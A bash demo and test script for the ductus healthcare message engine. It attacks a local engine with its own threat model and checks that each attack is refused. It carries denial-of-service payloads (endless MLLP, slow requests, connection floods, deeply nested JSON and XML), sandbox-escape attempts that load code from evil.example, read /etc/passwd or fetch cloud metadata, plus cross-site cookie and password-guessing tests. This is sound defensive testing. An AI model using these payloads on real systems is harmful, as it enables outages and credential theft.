#!/usr/bin/env bash
# The v0.9 demo: the threat model's attacks (docs/operate/security.md) against a running engine,
# each refused, while a hospital's feed goes on beside them.
#   1. The network and senders: an MLLP message that never ends, junk with no message in it, an
#      HTTP body over the limit, JSON and XML nested to overflow a stack (either one
#      stopped the whole engine before 0.9), a request sent a byte at a time, a connection flood.
#   2. People: no token, a wrong one, every operation that needs a role with a token below it, a
#      payload without `payloads`, a change made with a session's cookie from another site, guessing a password.
#   3. Interface code: imports of the server's files, Node and the internet, the JavaScript
#      engine's own operations, a cloud's metadata address, a host not on `fetch.allow`, a redirect
#      to one, a thread put to sleep for good.
# At the end: the same process, every message of the feed delivered once. Each refusal has
# its opposite checked beside it (the allowed host answers, the right permission reads), since a
# demo where everything fails would "refuse" everything too. Patient data in logs and mail:
# demo-canary.sh. `allow:` and client certificates: demo-allow.sh, demo-tls.sh.
set -euo pipefail
source "$(dirname "${BASH_SOURCE[0]}")/dev/db.sh"

BIN=$(realpath "${BIN:-${CARGO_TARGET_DIR:-target}/release/ductus}")
DB=$DUCTUS_DATABASE_URL
P=$(mktemp -d)
API=http://127.0.0.1:7793
export DUCTUS_API_URL=$API
FEED=${FEED:-900} # messages, 20 a second: longer than the slowest attack (a head's 30 s)
USER_=test-user-security
fail=""
q() { psql -tA "$DB" -c "$1"; }
psql -q "$DB" -c "TRUNCATE messages, deliveries, dedupe_keys"
forget_test_users $USER_

cd "$P"
mkdir -p interfaces/sec-{feed,code,json,xml,wait} out
cat >ductus.yaml <<'EOF'
api: { listen: 127.0.0.1:7793 }
listeners: { max_connections: 50 }
fetch: { allow: [localhost] }
EOF
cat >interfaces/sec-feed/interface.yaml <<'EOF'
name: sec-feed
source: { mllp: { port: 6781, max_message_mb: 1 } }
ordering: { key: PID-3.1 }
destinations: { lab: { mllp: { host: 127.0.0.1, port: 6782 } } }
EOF
for format in json xml; do
  cat >interfaces/sec-$format/interface.yaml <<EOF
name: sec-$format
source: { http: { port: 8093, path: /$format } }
format: $format
ordering: { key: patient.mrn }
destinations: { files: { file: { dir: ../../out } } }
EOF
done
sed -i 's|patient.mrn|patient/mrn|' interfaces/sec-xml/interface.yaml
cat >interfaces/sec-code/interface.yaml <<'EOF'
name: sec-code
source: { mllp: { port: 6783 } }
script: attack.ts
destinations: { files: { file: { dir: ../../out } } }
EOF
# What a hostile developer would write: the message says what to try. What came of it is the
# quarantine's reason.
cat >interfaces/sec-code/attack.ts <<'EOF'
import { fetch, quarantine, type Message } from "@ductus/sdk";
export async function transform(msg: Message): Promise<Message> {
  const [how, what] = [msg.get("PID-5.1"), msg.get("PID-5.2")];
  let said: string;
  try {
    if (how === "import") said = `GOT IN: ${Object.keys(await import(what))}`;
    else if (how === "fetch") said = `GOT IN: ${(await fetch(what)).status}`;
    else said = `GOT IN: ${await new Function(`return ${what}`)()}`;
  } catch (e) {
    said = `refused: ${e}`;
  }
  throw quarantine(said);
}
EOF
cat >interfaces/sec-wait/interface.yaml <<'EOF'
name: sec-wait
source: { mllp: { port: 6784 } }
script: wait.ts
destinations: { files: { file: { dir: ../../out } } }
EOF
cat >interfaces/sec-wait/wait.ts <<'EOF'
import type { Message } from "@ductus/sdk";
export function transform(msg: Message): Message {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0);
  return msg;
}
EOF
# The allowed host: answers 200, or sends the caller on to somewhere that isn't allowed.
cat >web.py <<'EOF'
import http.server
class Web(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302 if self.path.startswith("/to/") else 200)
        if self.path.startswith("/to/"):
            self.send_header("Location", "http://" + self.path[4:])
        self.send_header("Content-Length", "0")
        self.end_headers()
    def log_message(self, *_):
        pass
print("ready", flush=True)
http.server.ThreadingHTTPServer(("127.0.0.1", 8094), Web).serve_forever()
EOF
# The attackers. Each prints one line: what came of it.
cat >attack.py <<'EOF'
import socket, sys, time

def connect(port):
    s = socket.create_connection(("127.0.0.1", port), 5)
    s.settimeout(5)
    return s

def closed(s):
    """Whether the engine ended the connection (within the timeout)."""
    try:
        return s.recv(65536) == b""
    except (ConnectionResetError, BrokenPipeError):
        return True
    except socket.timeout:
        return False

def pour(port, first, chunk, megabytes):
    s, sent = connect(port), 0
    try:
        s.sendall(first)
        while sent < megabytes << 20:
            s.sendall(chunk)
            sent += len(chunk)
    except (ConnectionResetError, BrokenPipeError):
        return s, sent, True
    return s, sent, False

def mllp(port, text):
    s = connect(port)
    s.sendall(b"\x0b" + text.encode() + b"\x1c\r")
    return s.recv(65536)

what = sys.argv[1]
if what == "endless":
    s, sent, cut = pour(6781, b"\x0bMSH|^~\\&|A|B|C|D|1||ADT^A08|1|P|2.5\r", b"Z" * 65536, 200)
    print("closed" if cut or closed(s) else "STILL OPEN", "after about", sent >> 20, "MB of 200")
elif what == "junk":
    s, sent, cut = pour(6781, b"", b"Z" * 65536, 200)
    print("cut off" if cut else "read and dropped", sent >> 20, "MB")
elif what == "slow":
    s, began = connect(8093), time.time()
    s.settimeout(1)
    s.sendall(b"POST /json HTTP/1.1\r\nHost: x\r\nX-Slow: ")
    while time.time() - began < 60:
        try:
            s.sendall(b"a")
            if s.recv(4096) == b"":
                break
        except socket.timeout:
            continue
        except OSError:
            break
    else:
        sys.exit("STILL OPEN after 60 s")
    print(f"closed after {time.time() - began:.0f} s")
elif what == "flood":
    held = [connect(6783) for _ in range(150)]
    time.sleep(1)
    refused = 0
    for s in held:
        s.settimeout(0.01)
        refused += closed(s)
    print("open", len(held) - refused, "refused", refused)
elif what == "code":
    text = f"MSH|^~\\&|A|B|C|D|1||ADT^A08|1|P|2.5\rPID|1||7||{sys.argv[3]}^{sys.argv[4]}\r"
    assert b"MSA|AA" in mllp(int(sys.argv[2]), text)
elif what == "nested-json":
    # One message's nesting hidden in strings (RUSTSEC-2026-0650): 120 levels, 400 times over.
    nested = "1"
    for _ in range(400):
        text = ("[" * 120 + nested + "]" * 120).replace("\\", "\\u005c").replace('"', "\\u0022")
        nested = '{"$serde_json::private::RawValue":"' + text + '"}'
    sys.stdout.write(nested)
elif what == "nested-xml":
    sys.stdout.write("<a>" * 500_000)
EOF

pids=()
cleanup() {
  for pid in "${pids[@]}"; do kill -INT "$pid" 2>/dev/null || true; done
  [ -n "${WEB:-}" ] && kill "$WEB" 2>/dev/null || true
  forget_tokens "security-%-$$" || true
  forget_test_users $USER_ || true
}
trap cleanup EXIT
wait_for() { # seconds condition
  local end=$((SECONDS + $1))
  until eval "$2"; do
    [ $SECONDS -ge $end ] && return 1
    sleep 0.3
  done
}
python3 web.py >web.log 2>&1 &
WEB=$!
"$BIN" sink --port 6782 >sink.log 2>&1 &
pids+=($!)
wait_for 10 'grep ready web.log >/dev/null' || { cat web.log; exit 1; }
"$BIN" run >run.log 2>&1 &
ENGINE=$!
pids+=("$ENGINE")
until grep "started interfaces=" run.log >/dev/null 2>&1; do kill -0 $ENGINE || { cat run.log; exit 1; }; sleep 0.2; done
echo "engine: pid $ENGINE, log $P/run.log"
# After each group: the same process still answers.
alive() {
  if ! kill -0 $ENGINE 2>/dev/null || ! curl -sf -m 5 "$API/api/v1/health" >/dev/null; then
    echo "FAIL: the engine is gone after: $1"
    tail -20 run.log
    exit 1
  fi
}
said() { printf '   %-58s %s\n' "$1" "$2"; }
expect() { # what got pattern
  said "$1" "$2"
  [[ "$2" == $3 ]] || fail+=" [$1: $2]"
}
logged() { wait_for 5 "grep -F \"$1\" run.log >/dev/null" || fail+=" not-logged($1)"; }

"$BIN" gen --to 127.0.0.1:6781 --count "$FEED" --rate 20 --patients 20 >gen.log 2>&1 &
GEN=$!
python3 attack.py slow >slow.txt 2>&1 &
SLOW=$!

echo "== the network and senders (the feed goes on at 20 messages a second)"
before=$(awk '/VmRSS/ {print int($2 / 1024)}' /proc/$ENGINE/status)
expect "an MLLP message that never ends (limit 1 MB)" "$(python3 attack.py endless)" "closed after *"
logged "a message over the listener's limit"
expect "200 MB with no message in it" "$(python3 attack.py junk)" "read and dropped 200 MB"
after=$(awk '/VmRSS/ {print int($2 / 1024)}' /proc/$ENGINE/status)
said "the engine's memory, before and after" "$before MB, $after MB"
[ $((after - before)) -lt 100 ] || fail+=" memory($before->$after)"
post() { # path file
  curl -s -m 30 -o answer -w '%{http_code}' -H 'Expect:' --data-binary "@$2" "http://127.0.0.1:8093/$1" || true
}
head -c 20000000 /dev/zero | tr '\0' 'Z' >big
expect "a 20 MB HTTP body (limit 16 MB)" "$(post json big)" 413
python3 attack.py nested-json >nested.json
said "JSON nested 48,000 deep ($(($(stat -c %s nested.json) / 1024)) KB)" "$(post json nested.json), engine up"
alive "nested JSON"
python3 attack.py nested-xml >nested.xml
said "XML nested 500,000 deep ($(($(stat -c %s nested.xml) / 1024)) KB)" "$(post xml nested.xml), engine up"
alive "nested XML"
echo '{"patient":{"mrn":"1"}}' >good.json
echo '<m><patient><mrn>1</mrn></patient></m>' >good.xml
expect "(an ordinary JSON and XML message)" "$(post json good.json) $(post xml good.xml)" "20[0-9] 20[0-9]"
expect "150 connections at once (limit 50)" "$(python3 attack.py flood)" "open 50 refused 100"
logged "refusing connections: the listener holds its"
# The keys were read, so the nested ones went through the same reader.
expect "(those two messages' keys)" "$(q "SELECT string_agg(interface || '=' || ordering_key, ' ' ORDER BY interface) FROM messages WHERE interface IN ('sec-json', 'sec-xml') AND ordering_key <> ''")" "sec-json=1 sec-xml=1"
alive "the network's attacks"

echo "== people"
VIEWER=$("$BIN" token create "security-viewer-$$" --role viewer 2>/dev/null)
OPERATOR=$("$BIN" token create "security-operator-$$" --role operator 2>/dev/null)
READER=$("$BIN" token create "security-reader-$$" --role viewer --permission payloads 2>/dev/null)
code() { # method path token [curl options]
  local method=$1 path=$2 token=$3
  shift 3
  curl -s -m 20 -o answer -w '%{http_code}' -X "$method" ${token:+-H "Authorization: Bearer $token"} "$@" "$API/api/v1$path" || true
}
expect "messages with no token" "$(code GET /interfaces/sec-feed/messages "")" 401
expect "a guessed token" "$(code GET /interfaces/sec-feed/messages dtk_guessed)" 401
expect "(a viewer's token)" "$(code GET /interfaces/sec-feed/messages "$VIEWER")" 200
expect "a viewer pauses a destination" "$(code POST /interfaces/sec-feed/destinations/lab/pause "$VIEWER")" 403
expect "an operator makes an admin" "$(code POST /users "$OPERATOR" -H 'Content-Type: application/json' -d '{}')" 403
expect "an operator reads the audit log" "$(code GET /audit "$OPERATOR")" 403
ID=$(q "SELECT id FROM messages WHERE interface = 'sec-feed' ORDER BY id LIMIT 1")
shown() { python3 -c 'import json; d = json.load(open("answer")); print(*("shown" if x else "hidden" for x in (d.get("payload"), d.get("ordering_key"))), sep=", ")'; }
code GET "/messages/$ID" "$VIEWER" >/dev/null
expect "a viewer opens a message: payload, MRN" \
  "$(shown)" "hidden, hidden"
code GET "/messages/$ID" "$READER" >/dev/null
expect "(with the payloads permission)" "$(shown)" "shown, shown"
PASSWORD="correct horse battery $$"
echo "$PASSWORD" | "$BIN" user create $USER_ --role admin --password-stdin >/dev/null
signin() { # password
  curl -s -m 20 -D headers -o answer -w '%{http_code}' -H 'X-Ductus: 1' -H 'Content-Type: application/json' \
    -d "{\"username\": \"$USER_\", \"password\": \"$1\"}" "$API/api/v1/session" || true
}
expect "(an admin signs in)" "$(signin "$PASSWORD")" 200
COOKIE=$(sed -n 's/^[Ss]et-[Cc]ookie: \(__Host-ductus_session=[^;]*\).*/\1/p' headers | tr -d '\r')
expect "another site's page uses the admin's cookie to drain" "$(code POST /drain "" -H "Cookie: $COOKIE" -H 'Origin: https://evil.example')" 403
expect "(the cookie reads, so it was a live one)" "$(code GET /session "" -H "Cookie: $COOKIE")" 200
guesses=""
for n in 1 2 3 4 5 6; do guesses+="$(signin "guess number $n of many") "; done
expect "guessing the admin's password" "$guesses" "401 401 401 401 4?? 429 "
expect "the right one, once locked" "$(signin "$PASSWORD")" 429
alive "people's attacks"

echo "== interface code"
try() { # label how what pattern
  local last
  last=$(q "SELECT coalesce(max(id), 0) FROM messages WHERE interface = 'sec-code'")
  python3 attack.py code 6783 "$2" "$3"
  local reason="SELECT d.last_error FROM deliveries d JOIN messages m ON m.id = d.message_id WHERE m.interface = 'sec-code' AND m.id > $last AND d.last_error IS NOT NULL"
  wait_for 20 "[ -n \"\$(q \"$reason\")\" ]" || true
  alive "$1"
  local got
  got=$(q "$reason" | sed -n 1p)
  said "$1" "${got:0:120}"
  [[ "$got" == $4 ]] || fail+=" [$1: $got]"
}
try "reads /etc/passwd" import /etc/passwd "*refused: *outside the project folder*"
try "loads Node's file system" import node:fs "*refused: *not allowed*"
try "loads code from the internet" import https://evil.example/x.js "*refused: *not allowed*"
try "loads the JavaScript engine's own modules" import ext:core/ops "*refused: *only allowed from ext:*"
try "aborts the engine through its own operations" run "Deno.core.ops.op_panic('gone')" "*refused: *Deno is not defined*"
try "asks for the process" run "process.env" "*refused: *process is not defined*"
try "fetches a cloud's credentials" fetch http://169.254.169.254/latest/meta-data/ "*refused: *link-local*"
try "fetches a host not on fetch.allow" fetch http://evil.example/ "*refused: *isn't on \`fetch.allow\`*"
try "is redirected there by an allowed host" fetch http://localhost:8094/to/evil.example/ "*refused: *isn't on \`fetch.allow\`*"
try "(the allowed host itself)" fetch http://localhost:8094/ "*GOT IN: 200*"
python3 attack.py code 6784 x x
wait_for 60 'grep -E "sec-wait.*(runaway|stopped|held)|(runaway|stopped|held).*sec-wait" run.log >/dev/null' && stopped=stopped || stopped="STILL ASLEEP"
expect "puts its thread to sleep for good" "$stopped" stopped
try "(another interface's code, after that)" run "1 + 1" "*GOT IN: 2*"

echo "== through all of it"
wait $SLOW || fail+=" slow"
expect "a request sent a byte at a time (limit 30 s)" "$(cat slow.txt)" "closed after 3[0-9] s"
wait $GEN || fail+=" gen"
said "the feed's sender" "$(tail -1 gen.log)"
wait_for 60 '[ "$(q "SELECT count(*) FROM deliveries d JOIN messages m ON m.id = d.message_id WHERE m.interface = '"'sec-feed'"' AND d.status = 1")" = "$FEED" ]' || true
delivered=$(q "SELECT count(*) || ' delivered of ' || (SELECT count(*) FROM messages WHERE interface = 'sec-feed') || ' stored' FROM deliveries d JOIN messages m ON m.id = d.message_id WHERE m.interface = 'sec-feed' AND d.status = 1")
expect "the feed ($FEED sent)" "$delivered" "$FEED delivered of $FEED stored"
alive "everything"
expect "the engine" "pid $ENGINE, $(grep -c "started interfaces=" run.log) start" "pid $ENGINE, 1 start"
grep "panicked" run.log && fail+=" a-panic"

if [ -z "$fail" ]; then echo PASS; else echo "FAIL:$fail"; tail -20 run.log | cut -c1-300; exit 1; fi
